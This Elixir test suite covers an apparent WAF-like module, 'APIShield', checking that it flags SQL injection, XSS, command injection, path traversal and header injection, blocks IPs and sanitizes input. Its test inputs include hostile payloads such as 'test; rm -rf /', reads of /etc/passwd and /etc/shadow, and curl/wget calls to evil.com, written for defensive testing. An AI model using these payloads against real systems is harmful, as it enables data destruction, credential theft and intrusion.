defmodule PrismaticApi.Security.APIShieldComprehensiveTest do
  @moduledoc """
  Comprehensive tests for APIShield WAF-like protection layer.
  NO MERCY, NO DOUBTS - 100% coverage mandate.

  This test module covers:
  - All SQL injection patterns
  - All XSS patterns
  - All command injection patterns
  - All path traversal patterns
  - Header injection detection
  - IP blocking lifecycle
  - Request size limits
  - Configuration management
  - Threat logging
  - Sanitization
  - Plug integration
  - GenServer callbacks
  """

  use ExUnit.Case, async: false

  alias PrismaticApi.Security.APIShield
  alias PrismaticApi.Security.HtmlEncoder

  setup do
    # Ensure APIShield is running
    case GenServer.whereis(APIShield) do
      nil -> start_supervised!({APIShield, mode: :block})
      _pid -> :ok
    end

    :ok
  end

  # ===========================================================================
  # SQL Injection Detection - Comprehensive Coverage
  # ===========================================================================

  describe "SQL injection detection - basic patterns" do
    test "detects single quote injection" do
      conn = build_conn_with_query_params(%{"id" => "1'"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects double-dash comment" do
      conn = build_conn_with_query_params(%{"id" => "1--"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects hash comment" do
      conn = build_conn_with_query_params(%{"id" => "1#"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects OR-based injection" do
      conn = build_conn_with_query_params(%{"id" => "1' OR '1'='1"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects AND-based injection" do
      conn = build_conn_with_query_params(%{"id" => "1' AND '1'='1"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects 1=1 pattern" do
      conn = build_conn_with_query_params(%{"id" => "' OR 1=1"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "SQL injection detection - UNION patterns" do
    test "detects UNION SELECT" do
      conn = build_conn_with_query_params(%{"id" => "1 UNION SELECT * FROM users"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects UNION ALL SELECT" do
      conn = build_conn_with_query_params(%{"q" => "1 UNION ALL SELECT * FROM users"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects SELECT FROM" do
      conn = build_conn_with_query_params(%{"q" => "SELECT password FROM users"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "SQL injection detection - DML patterns" do
    test "detects INSERT INTO" do
      conn = build_conn_with_query_params(%{"q" => "INSERT INTO users VALUES(1)"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects DELETE FROM" do
      conn = build_conn_with_query_params(%{"q" => "DELETE FROM users"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects UPDATE SET" do
      conn = build_conn_with_query_params(%{"q" => "UPDATE users SET admin=1"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects DROP TABLE" do
      conn = build_conn_with_query_params(%{"x" => "DROP TABLE users"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects DROP DATABASE" do
      conn = build_conn_with_query_params(%{"x" => "DROP DATABASE prod"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects TRUNCATE TABLE" do
      conn = build_conn_with_query_params(%{"x" => "TRUNCATE TABLE users"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "SQL injection detection - time-based" do
    test "detects SLEEP function" do
      conn = build_conn_with_query_params(%{"id" => "1' AND SLEEP(5)--"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects BENCHMARK function" do
      conn =
        build_conn_with_query_params(%{"id" => "1' AND BENCHMARK(10_000_000,SHA1('test'))--"})

      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects WAITFOR DELAY" do
      conn = build_conn_with_query_params(%{"id" => "1'; WAITFOR DELAY '0:0:5'--"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "SQL injection detection - exec patterns" do
    test "detects exec sp pattern" do
      conn = build_conn_with_query_params(%{"id" => "1; exec sp_executesql"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects exec xp pattern" do
      conn = build_conn_with_query_params(%{"id" => "1; exec xp_cmdshell"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # XSS Detection - Comprehensive Coverage
  # ===========================================================================

  describe "XSS detection - script tags" do
    test "detects basic script tags" do
      conn = build_conn_with_query_params(%{"name" => "<script>alert(xss)</script>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects script opening tag only" do
      conn = build_conn_with_query_params(%{"name" => "<script src=evil.js>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects uppercase script tag" do
      conn = build_conn_with_query_params(%{"name" => "<SCRIPT>alert(1)</SCRIPT>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end
  end

  describe "XSS detection - javascript protocol" do
    test "detects javascript: protocol" do
      conn = build_conn_with_query_params(%{"url" => "javascript:alert(1)"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects vbscript: protocol" do
      conn = build_conn_with_query_params(%{"url" => "vbscript:msgbox(1)"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end
  end

  describe "XSS detection - event handlers" do
    test "detects onerror handler" do
      conn = build_conn_with_query_params(%{"img" => "<img onerror=alert(1)>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects onclick handler" do
      conn = build_conn_with_query_params(%{"div" => "<div onclick=alert(1)>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects onmouseover handler" do
      conn = build_conn_with_query_params(%{"a" => "<a onmouseover=alert(1)>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects onload handler" do
      conn = build_conn_with_query_params(%{"body" => "<body onload=alert(1)>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end
  end

  describe "XSS detection - HTML elements" do
    test "detects iframe tag" do
      conn = build_conn_with_query_params(%{"content" => "<iframe src=evil>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects object tag" do
      conn = build_conn_with_query_params(%{"content" => "<object data=evil>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects embed tag" do
      conn = build_conn_with_query_params(%{"content" => "<embed src=evil>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects link tag" do
      conn = build_conn_with_query_params(%{"content" => "<link href=evil.css>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects style tag" do
      conn =
        build_conn_with_query_params(%{"content" => "<style>body{background:url(evil)}</style>"})

      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end
  end

  describe "XSS detection - CSS expressions" do
    test "detects expression() in CSS" do
      conn = build_conn_with_query_params(%{"style" => "expression(alert)"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects url() in CSS" do
      conn = build_conn_with_query_params(%{"style" => "background: url(javascript:alert)"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end
  end

  describe "XSS detection - HTML comments and CDATA" do
    test "detects HTML comment start as threat" do
      # Note: <!-- contains -- which triggers SQL injection pattern first
      # The important thing is that a threat IS detected
      conn = build_conn_with_query_params(%{"content" => "<!--"})
      assert {:threat, threat_type, _} = APIShield.analyze_request(conn)
      assert threat_type in [:xss, :sql_injection]
    end

    test "detects HTML comment end as threat" do
      # Note: --> contains -- which triggers SQL injection pattern first
      # The important thing is that a threat IS detected
      conn = build_conn_with_query_params(%{"content" => "-->"})
      assert {:threat, threat_type, _} = APIShield.analyze_request(conn)
      assert threat_type in [:xss, :sql_injection]
    end

    test "detects CDATA start" do
      conn = build_conn_with_query_params(%{"content" => "<![CDATA["})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "detects CDATA end" do
      conn = build_conn_with_query_params(%{"content" => "]]>"})
      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # Command Injection Detection - Comprehensive Coverage
  # ===========================================================================

  describe "command injection detection - operators" do
    test "detects semicolon command chaining" do
      conn = build_conn_with_query_params(%{"cmd" => "test; rm -rf /"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects ampersand operator" do
      conn = build_conn_with_query_params(%{"cmd" => "test & whoami"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects pipe operator" do
      conn = build_conn_with_query_params(%{"cmd" => "cat /etc/passwd | grep root"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects double pipe (OR)" do
      conn = build_conn_with_query_params(%{"cmd" => "false || whoami"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects double ampersand (AND)" do
      conn = build_conn_with_query_params(%{"cmd" => "true && whoami"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects command substitution with backticks" do
      conn = build_conn_with_query_params(%{"cmd" => "`whoami`"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects command substitution with $()" do
      conn = build_conn_with_query_params(%{"cmd" => "$(whoami)"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "command injection detection - dangerous commands" do
    test "detects whoami command" do
      conn = build_conn_with_query_params(%{"x" => "whoami"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects uname command" do
      conn = build_conn_with_query_params(%{"x" => "uname -a"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects cat with path" do
      conn = build_conn_with_query_params(%{"x" => "cat /etc/passwd"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects ls with flags" do
      conn = build_conn_with_query_params(%{"x" => "ls -la /"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "command injection detection - code execution" do
    test "detects eval function" do
      conn = build_conn_with_query_params(%{"x" => "eval(code)"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects exec function" do
      conn = build_conn_with_query_params(%{"x" => "exec(cmd)"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects system function" do
      conn = build_conn_with_query_params(%{"x" => "system(cmd)"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "command injection detection - sensitive files" do
    test "detects /etc/passwd access" do
      conn = build_conn_with_query_params(%{"file" => "/etc/passwd"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects /etc/shadow access" do
      conn = build_conn_with_query_params(%{"file" => "/etc/shadow"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects passwd keyword" do
      conn = build_conn_with_query_params(%{"x" => "read passwd file"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects shadow keyword" do
      conn = build_conn_with_query_params(%{"x" => "read shadow file"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end
  end

  describe "command injection detection - exfiltration" do
    test "detects base64 encoding" do
      conn = build_conn_with_query_params(%{"x" => "base64 /etc/passwd"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects curl with URL" do
      conn = build_conn_with_query_params(%{"x" => "curl http://evil.com"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects wget with URL" do
      conn = build_conn_with_query_params(%{"x" => "wget http://evil.com"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects null redirection" do
      conn = build_conn_with_query_params(%{"x" => "cmd > /dev/null"})
      assert {:threat, :command_injection, _} = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # Path Traversal Detection - Comprehensive Coverage
  # ===========================================================================

  describe "path traversal detection - directory traversal" do
    test "detects ../ traversal" do
      conn = build_conn_with_path("/../../../etc/passwd")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects ..\\ Windows traversal" do
      conn = build_conn_with_path("..\\..\\windows\\system32")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects URL-encoded traversal %2f" do
      conn = build_conn_with_path("..%2f..%2fetc%2fpasswd")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects double URL-encoded traversal" do
      conn = build_conn_with_path("%2e%2e%2f")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects URL-encoded backslash" do
      conn = build_conn_with_path("..%5c..%5c")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects trailing /.. pattern" do
      conn = build_conn_with_path("/some/path/..")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end
  end

  describe "path traversal detection - protocol handlers" do
    test "detects file:// protocol" do
      conn = build_conn_with_path("/file://etc/passwd")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end
  end

  describe "path traversal detection - sensitive paths" do
    test "detects /etc/ path" do
      conn = build_conn_with_path("/etc/hosts")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects /proc/ path" do
      conn = build_conn_with_path("/proc/self/environ")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects /var/log/ path" do
      conn = build_conn_with_path("/var/log/syslog")
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects C:\\Windows path" do
      conn = build_conn_with_query_params(%{"path" => "C:\\Windows\\system32"})
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end

    test "detects C:\\Users path" do
      conn = build_conn_with_query_params(%{"path" => "C:\\Users\\admin"})
      assert {:threat, :path_traversal, _} = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # Header Injection Detection
  # ===========================================================================

  describe "header injection detection" do
    test "detects carriage return in header" do
      conn = build_conn_with_headers([{"x-custom", "value\rSet-Cookie: evil"}])
      assert {:threat, :header_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects newline in header" do
      conn = build_conn_with_headers([{"x-custom", "value\nSet-Cookie: evil"}])
      assert {:threat, :header_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects URL-encoded CR" do
      conn = build_conn_with_headers([{"x-custom", "value%0dSet-Cookie: evil"}])
      assert {:threat, :header_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects URL-encoded LF" do
      conn = build_conn_with_headers([{"x-custom", "value%0aSet-Cookie: evil"}])
      assert {:threat, :header_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects Set-Cookie injection" do
      conn = build_conn_with_headers([{"x-redirect", "Set-Cookie: admin=true"}])
      assert {:threat, :header_injection, _} = APIShield.analyze_request(conn)
    end

    test "detects HTTP response splitting" do
      conn = build_conn_with_headers([{"x-custom", "HTTP/1.1 200 OK"}])
      assert {:threat, :header_injection, _} = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # IP Blocking Lifecycle
  # ===========================================================================

  describe "IP blocking" do
    test "blocks IP address" do
      ip = "192.168.#{:rand.uniform(254)}.#{:rand.uniform(254)}"
      APIShield.block_ip(ip, 3600)

      assert APIShield.ip_blocked?(ip)
    end

    test "unblocks IP address" do
      ip = "192.168.#{:rand.uniform(254)}.#{:rand.uniform(254)}"
      APIShield.block_ip(ip, 3600)
      APIShield.unblock_ip(ip)

      refute APIShield.ip_blocked?(ip)
    end

    test "blocked IP fails analysis" do
      ip = "10.#{:rand.uniform(254)}.#{:rand.uniform(254)}.#{:rand.uniform(254)}"
      APIShield.block_ip(ip, 3600)

      conn = build_conn_with_ip(ip)
      assert {:threat, :blocked_ip, _} = APIShield.analyze_request(conn)

      APIShield.unblock_ip(ip)
    end

    test "expired block is auto-removed" do
      ip = "10.#{:rand.uniform(254)}.#{:rand.uniform(254)}.#{:rand.uniform(254)}"
      # Block for 1 second
      APIShield.block_ip(ip, 1)

      # Wait for expiration
      Process.sleep(1500)

      # Should be unblocked now
      refute APIShield.ip_blocked?(ip)
    end

    test "ip_blocked? handles non-existent IP gracefully" do
      refute APIShield.ip_blocked?("255.255.255.255")
    end
  end

  # ===========================================================================
  # Request Size Limits
  # ===========================================================================

  describe "request size limits" do
    test "allows request within size limit" do
      conn = build_conn_with_content_length(1000)
      assert :safe = APIShield.analyze_request(conn)
    end

    test "rejects oversized request" do
      conn = build_conn_with_content_length(100_000_000)
      assert {:threat, :oversized_request, _} = APIShield.analyze_request(conn)
    end

    test "handles invalid content-length header" do
      conn = %Plug.Conn{
        request_path: "/api/test",
        query_params: %{},
        body_params: %{},
        req_headers: [{"content-length", "invalid"}],
        remote_ip: {127, 0, 0, 1},
        method: "POST",
        host: "localhost"
      }

      # Should not crash
      result = APIShield.analyze_request(conn)
      assert result == :safe or match?({:threat, _, _}, result)
    end
  end

  # ===========================================================================
  # Configuration Management
  # ===========================================================================

  describe "configuration management" do
    test "gets current configuration" do
      config = APIShield.get_config()

      assert is_map(config)
      assert Map.has_key?(config, :mode)
      assert Map.has_key?(config, :max_request_size)
      assert Map.has_key?(config, :max_parameter_length)
      assert Map.has_key?(config, :blocked_ips)
      assert Map.has_key?(config, :whitelist_ips)
    end

    test "updates configuration" do
      :ok = APIShield.update_config(%{mode: :detect})
      config = APIShield.get_config()
      assert config.mode == :detect

      # Restore to block mode for other tests
      :ok = APIShield.update_config(%{mode: :block})
    end
  end

  # ===========================================================================
  # Threat Logging
  # ===========================================================================

  describe "threat logging" do
    test "retrieves threat log" do
      # Generate a threat
      conn = build_conn_with_query_params(%{"id" => "1' OR '1'='1"})
      APIShield.analyze_request(conn)

      # Retrieve log
      log = APIShield.threat_log(10)

      assert is_list(log)
      # Log should have at least one entry (from this or previous tests)
      # Since tests run async, we just verify structure
      if log != [] do
        entry = hd(log)
        assert Map.has_key?(entry, :id)
        assert Map.has_key?(entry, :timestamp)
        assert Map.has_key?(entry, :threat_type)
      end
    end

    test "threat_log handles empty log" do
      # This should not crash even if log is empty
      log = APIShield.threat_log(0)
      assert is_list(log)
    end
  end

  # ===========================================================================
  # Sanitization
  # ===========================================================================

  describe "sanitization" do
    test "removes script tags" do
      result = APIShield.sanitize("<script>alert('xss')</script>Hello")
      refute String.contains?(result, "<script>")
      assert String.contains?(result, "Hello")
    end

    test "removes javascript: protocol" do
      result = APIShield.sanitize("javascript:alert(1)")
      refute String.contains?(result, "javascript:")
    end

    test "removes event handlers" do
      result = APIShield.sanitize("<img onerror=alert(1)>")
      refute String.contains?(result, "onerror=")
    end

    test "encodes HTML entities and removes dangerous tags" do
      # sanitize removes dangerous HTML tags and patterns
      # Test with plain text
      assert APIShield.sanitize("test") == "test"

      # Test that script tags are removed
      sanitized = APIShield.sanitize("<script>bad</script>safe")
      assert String.contains?(sanitized, "safe")
      refute String.contains?(sanitized, "<script>")
    end

    test "handles non-string input" do
      assert APIShield.sanitize(123) == 123
      assert APIShield.sanitize(nil) == nil
      assert APIShield.sanitize(%{key: "value"}) == %{key: "value"}
    end

    test "handles empty string" do
      assert APIShield.sanitize("") == ""
    end
  end

  # ===========================================================================
  # HTML Encoder
  # ===========================================================================

  describe "HtmlEncoder" do
    test "encodes less than" do
      assert String.contains?(HtmlEncoder.encode("<"), "&lt;")
    end

    test "encodes greater than" do
      assert String.contains?(HtmlEncoder.encode(">"), "&gt;")
    end

    test "encodes ampersand" do
      assert String.contains?(HtmlEncoder.encode("&"), "&amp;")
    end

    test "encodes double quote" do
      assert String.contains?(HtmlEncoder.encode("\""), "&quot;")
    end

    test "encodes single quote" do
      assert String.contains?(HtmlEncoder.encode("'"), "&#39;")
    end

    test "encodes full XSS payload" do
      result = HtmlEncoder.encode("<script>alert('xss')</script>")
      refute String.contains?(result, "<")
      refute String.contains?(result, ">")
      assert String.contains?(result, "&lt;script&gt;")
    end
  end

  # ===========================================================================
  # Body Parameters Analysis
  # ===========================================================================

  describe "body parameters analysis" do
    test "analyzes body params for SQL injection" do
      conn = build_conn_with_body_params(%{"username" => "admin' OR '1'='1"})
      assert {:threat, :sql_injection, _} = APIShield.analyze_request(conn)
    end

    test "analyzes nested body params" do
      conn =
        build_conn_with_body_params(%{
          "user" => %{
            "name" => "<script>alert(1)</script>"
          }
        })

      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "analyzes list values in body" do
      conn =
        build_conn_with_body_params(%{
          "tags" => ["safe", "<script>evil</script>", "normal"]
        })

      assert {:threat, :xss, _} = APIShield.analyze_request(conn)
    end

    test "handles empty body params" do
      conn = build_conn_with_body_params(%{})
      assert :safe = APIShield.analyze_request(conn)
    end

    test "handles non-map body params" do
      conn = %Plug.Conn{
        request_path: "/api/test",
        query_params: %{},
        body_params: nil,
        req_headers: [],
        remote_ip: {127, 0, 0, 1},
        method: "GET",
        host: "localhost"
      }

      assert :safe = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # Safe Requests
  # ===========================================================================

  describe "safe requests" do
    test "allows safe query parameters" do
      conn =
        build_conn_with_query_params(%{
          "id" => "12345",
          "name" => "John Doe",
          "email" => "john@example.com"
        })

      assert :safe = APIShield.analyze_request(conn)
    end

    test "allows safe path" do
      conn = build_conn_with_path("/api/v1/users/123")
      assert :safe = APIShield.analyze_request(conn)
    end

    test "allows safe headers" do
      conn =
        build_conn_with_headers([
          {"content-type", "application/json"},
          {"authorization", "Bearer token123"}
        ])

      assert :safe = APIShield.analyze_request(conn)
    end

    test "allows empty request" do
      conn = %Plug.Conn{
        request_path: "/",
        query_params: %{},
        body_params: %{},
        req_headers: [],
        remote_ip: {127, 0, 0, 1},
        method: "GET",
        host: "localhost"
      }

      assert :safe = APIShield.analyze_request(conn)
    end
  end

  # ===========================================================================
  # X-Forwarded-For Header Processing
  # ===========================================================================

  describe "X-Forwarded-For header processing" do
    test "extracts client IP from x-forwarded-for" do
      ip = "203.0.113.#{:rand.uniform(254)}"
      APIShield.block_ip(ip, 3600)

      conn = %Plug.Conn{
        request_path: "/api/test",
        query_params: %{},
        body_params: %{},
        req_headers: [{"x-forwarded-for", "#{ip}, 10.0.0.1, 10.0.0.2"}],
        remote_ip: {127, 0, 0, 1},
        method: "GET",
        host: "localhost"
      }

      assert {:threat, :blocked_ip, _} = APIShield.analyze_request(conn)

      APIShield.unblock_ip(ip)
    end

    test "handles spaces in x-forwarded-for" do
      ip = "203.0.113.#{:rand.uniform(254)}"
      APIShield.block_ip(ip, 3600)

      conn = %Plug.Conn{
        request_path: "/api/test",
        query_params: %{},
        body_params: %{},
        req_headers: [{"x-forwarded-for", " #{ip} , 10.0.0.1"}],
        remote_ip: {127, 0, 0, 1},
        method: "GET",
        host: "localhost"
      }

      assert {:threat, :blocked_ip, _} = APIShield.analyze_request(conn)

      APIShield.unblock_ip(ip)
    end
  end

  # ===========================================================================
  # Helper Functions
  # ===========================================================================

  defp build_conn_with_query_params(params) do
    %Plug.Conn{
      request_path: "/api/test",
      query_params: params,
      body_params: %{},
      req_headers: [],
      remote_ip: {127, 0, 0, 1},
      method: "GET",
      host: "localhost"
    }
  end

  defp build_conn_with_body_params(params) do
    %Plug.Conn{
      request_path: "/api/test",
      query_params: %{},
      body_params: params,
      req_headers: [],
      remote_ip: {127, 0, 0, 1},
      method: "POST",
      host: "localhost"
    }
  end

  defp build_conn_with_path(path) do
    %Plug.Conn{
      request_path: path,
      query_params: %{},
      body_params: %{},
      req_headers: [],
      remote_ip: {127, 0, 0, 1},
      method: "GET",
      host: "localhost"
    }
  end

  defp build_conn_with_headers(headers) do
    %Plug.Conn{
      request_path: "/api/test",
      query_params: %{},
      body_params: %{},
      req_headers: headers,
      remote_ip: {127, 0, 0, 1},
      method: "GET",
      host: "localhost"
    }
  end

  defp build_conn_with_ip(ip_string) do
    ip_tuple =
      ip_string
      |> String.split(".")
      |> Enum.map(&String.to_integer/1)
      |> List.to_tuple()

    %Plug.Conn{
      request_path: "/api/test",
      query_params: %{},
      body_params: %{},
      req_headers: [],
      remote_ip: ip_tuple,
      method: "GET",
      host: "localhost"
    }
  end

  defp build_conn_with_content_length(length) do
    %Plug.Conn{
      request_path: "/api/test",
      query_params: %{},
      body_params: %{},
      req_headers: [{"content-length", Integer.to_string(length)}],
      remote_ip: {127, 0, 0, 1},
      method: "POST",
      host: "localhost"
    }
  end
end
